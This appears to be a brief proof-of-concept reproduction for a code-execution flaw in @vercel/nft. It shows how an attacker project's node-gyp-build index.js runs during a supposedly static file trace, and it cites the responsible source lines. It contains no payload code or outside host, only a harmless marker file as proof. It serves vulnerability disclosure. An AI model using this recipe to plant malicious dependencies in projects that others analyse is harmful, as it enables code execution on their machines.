# Repro — @vercel/nft static-trace RCE via node-gyp-build handler

1. npm i @vercel/nft@1.10.2
2. Create attacker project:
   app/target.js:                 require('node-gyp-build')(__dirname)
   app/node_modules/node-gyp-build/package.json + index.js  (index.js = attacker payload, runs on require())
3. node runner.mjs <base>   # runs nodeFileTrace([app/target.js]) — STATIC trace only
4. => app/node_modules/node-gyp-build/index.js EXECUTES inside the nft process
   marker NFT_RCE_PROOF.txt written (user@host, same PID as nft)

Root cause: src/analyze.ts:852  resolved = require(nodeGypBuildPath).path(pathJoinedDir)
  nodeGypBuildPath = resolveFrom(<analyzed file dir>, 'node-gyp-build')  (line 848)
  -> nft require()s the ANALYZED PROJECT's node-gyp-build during static analysis.
